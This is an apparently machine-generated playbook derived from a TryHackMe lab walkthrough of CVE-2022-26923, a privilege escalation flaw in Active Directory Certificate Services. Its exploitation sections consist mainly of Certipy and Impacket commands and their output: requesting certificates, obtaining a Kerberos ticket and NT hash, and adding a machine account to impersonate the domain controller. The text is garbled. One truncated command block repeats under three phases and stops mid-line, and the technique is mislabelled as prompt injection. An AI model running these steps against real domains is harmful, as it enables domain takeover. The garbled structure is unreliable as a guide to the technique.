# CVE 2022 26923

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-00CFE40F2C270ECC`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: CVE-2022-26923.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/CVE-2022-26923.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** CVE 2022 26923.md
**Difficulty:** 

## Description

Walkthrough on the exploitation of CVE-2022-26923, a vulnerability in AD Certificate Services.

## Concept

Walkthrough on the exploitation of CVE-2022-26923, a vulnerability in AD Certificate Services.

## Objective

Reproduce the documented solution for CVE 2022 26923 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Introduction
- Exploiting CVE-2022-26923
- Exploiting CVE-2022-26923 (command 2)
- Exploiting CVE-2022-26923 (command 3)

## Tools

python, file, impacket

## Phases

### analysis: Introduction

Start Machine This room explores CVE-2022-26923, a vulnerability in Microsoft's Active Directory Certificate Service (AD CS) that allows any AD user to escalate their privileges to Domain Admin in a single hop! Research done and released as a whitepaper by SpecterOps showed that it was possible to exploit misconfigured certificate templates for privilege escalation and lateral movement. Based on the severity of the misconfiguration, it could allow any low-privileged user on the AD domain to esca

Documented artifact:
┌──(witty㉿kali)-[~/bug_hunter]
└─$ ssh thm@{target_ip}       
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ED25519 key fingerprint is SHA256:50ZqYlTFUYKTHHPzgPNzG0gSydLnknXL0Ea7lUs7tT8.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ED25519) to the list of known hosts.
thm@{target_ip}'s password: 

<REDACTED_SECRET> Windows [Version 10.0.17763.1098]
(c) 2018 Microsoft Corporation. All rights reserved.

lunar\thm@LUNDC C:\Users\thm>whoami
lunar\thm

**Expected:** showed that it was possible to exploit misconfigured certificate templates for privilege escalation and lateral movement.

### exploitation: Exploiting CVE-2022-26923

Now that we have covered the theory. Let's see it in action. Configuring DNS First, we need to configure some DNS values. Modify your /etc/hosts file and add the following entry: /etc/hosts Testing Certificate Generation Similar to the blog post, we will use Certipy for our exploitation, which has been installed for you on the AttackBox. Certipy is an offensive tool for enumeration and exploitation of AD CS vulnerabilities and misconfigurations. It integrates with Impacket for some of the exploi

Documented artifact:
{target_ip} lundc.lunar.eruca.com lundc lunar-LUNDC-CA lunar.eruca.com

**Expected:** [thm@thm]$ source /root/Rooms/CVE2022-26923/certipy/bin/activate
...
(certipy) [thm@thm]$ certipy req 'lunar.eruca.com/thm:Password1@@lundc.lunar.eruca.com' -ca LUNAR-LUNDC-CA -template User
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate
[*] Successfully requested certificate
[*] Request ID is 20
[*] Got certificate with UPN 'thm@lunar.eruca.com'
[*] Saved certificate and private key to 'thm.pfx'
...
(certipy) [thm@thm]$ certipy auth -pfx thm.pfx
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Using principal: thm@lunar.eruca.com
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'thm.ccache'
[*] Trying to retrieve NT hash for 'thm'
[*] Got NT hash for 'thm@lunar.eruca.com': 43460d636f269c709b20049cee36ae7a
...
(certipy) [thm@thm]$ addcomputer.py 'lunar.eruca.com/thm:Password1@' -method LDAPS -computer-name 'THMPC' -computer-pass 'Password1@'
Impacket v0.10.1.dev1 - Copyright 2022 SecureAuth Corporation

[*] Successfully added machine account THMPC$ with password Password1@.
...
(certipy) [thm@thm]$ certipy req 'lunar.eruca.com/THMPC$:Password1@@lundc.lunar.eruca.com' -ca LUNAR-LUNDC-CA -template Machine
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Re

### exploitation: Exploiting CVE-2022-26923 (command 2)

Now that we have covered the theory. Let's see it in action. Configuring DNS First, we need to configure some DNS values. Modify your /etc/hosts file and add the following entry: /etc/hosts Testing Certificate Generation Similar to the blog post, we will use Certipy for our exploitation, which has been installed for you on the AttackBox. Certipy is an offensive tool for enumeration and exploitation of AD CS vulnerabilities and misconfigurations. It integrates with Impacket for some of the exploi

Documented artifact:
lunar\thm@LUNDC C:\Users\thm>powershell
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Users\thm>

**Expected:** [thm@thm]$ source /root/Rooms/CVE2022-26923/certipy/bin/activate
...
(certipy) [thm@thm]$ certipy req 'lunar.eruca.com/thm:Password1@@lundc.lunar.eruca.com' -ca LUNAR-LUNDC-CA -template User
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate
[*] Successfully requested certificate
[*] Request ID is 20
[*] Got certificate with UPN 'thm@lunar.eruca.com'
[*] Saved certificate and private key to 'thm.pfx'
...
(certipy) [thm@thm]$ certipy auth -pfx thm.pfx
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Using principal: thm@lunar.eruca.com
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'thm.ccache'
[*] Trying to retrieve NT hash for 'thm'
[*] Got NT hash for 'thm@lunar.eruca.com': 43460d636f269c709b20049cee36ae7a
...
(certipy) [thm@thm]$ addcomputer.py 'lunar.eruca.com/thm:Password1@' -method LDAPS -computer-name 'THMPC' -computer-pass 'Password1@'
Impacket v0.10.1.dev1 - Copyright 2022 SecureAuth Corporation

[*] Successfully added machine account THMPC$ with password Password1@.
...
(certipy) [thm@thm]$ certipy req 'lunar.eruca.com/THMPC$:Password1@@lundc.lunar.eruca.com' -ca LUNAR-LUNDC-CA -template Machine
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Re

### exploitation: Exploiting CVE-2022-26923 (command 3)

Now that we have covered the theory. Let's see it in action. Configuring DNS First, we need to configure some DNS values. Modify your /etc/hosts file and add the following entry: /etc/hosts Testing Certificate Generation Similar to the blog post, we will use Certipy for our exploitation, which has been installed for you on the AttackBox. Certipy is an offensive tool for enumeration and exploitation of AD CS vulnerabilities and misconfigurations. It integrates with Impacket for some of the exploi

Documented artifact:
PS C:\Users\thm>Get-ADComputer THMPC -properties dnshostname,serviceprincipalname

DistinguishedName    : CN=THMPC,CN=Computers,DC=lunar,DC=eruca,DC=com                                                                
DNSHostName          : THMPC.lunar.eruca.com                                                                                         
Enabled              : True                                                                                                           
Name                 : THMPC2ObjectClass          : computer                                                                                                       
ObjectGUID           : f40260ee-2f74-4fa1-aa4c-f83bcf589c15                                                                           
SamAccountName       : THMPC$                                                                                                        
serviceprincipalname : {RestrictedKrbHost/THMPC.lunar.eruc

**Expected:** [thm@thm]$ source /root/Rooms/CVE2022-26923/certipy/bin/activate
...
(certipy) [thm@thm]$ certipy req 'lunar.eruca.com/thm:Password1@@lundc.lunar.eruca.com' -ca LUNAR-LUNDC-CA -template User
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate
[*] Successfully requested certificate
[*] Request ID is 20
[*] Got certificate with UPN 'thm@lunar.eruca.com'
[*] Saved certificate and private key to 'thm.pfx'
...
(certipy) [thm@thm]$ certipy auth -pfx thm.pfx
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Using principal: thm@lunar.eruca.com
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'thm.ccache'
[*] Trying to retrieve NT hash for 'thm'
[*] Got NT hash for 'thm@lunar.eruca.com': 43460d636f269c709b20049cee36ae7a
...
(certipy) [thm@thm]$ addcomputer.py 'lunar.eruca.com/thm:Password1@' -method LDAPS -computer-name 'THMPC' -computer-pass 'Password1@'
Impacket v0.10.1.dev1 - Copyright 2022 SecureAuth Corporation

[*] Successfully added machine account THMPC$ with password Password1@.
...
(certipy) [thm@thm]$ certipy req 'lunar.eruca.com/THMPC$:Password1@@lundc.lunar.eruca.com' -ca LUNAR-LUNDC-CA -template Machine
Certipy v3.0.0 - by Oliver Lyak (ly4k)

[*] Re

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `CVE-2022-26923.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/CVE-2022-26923.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
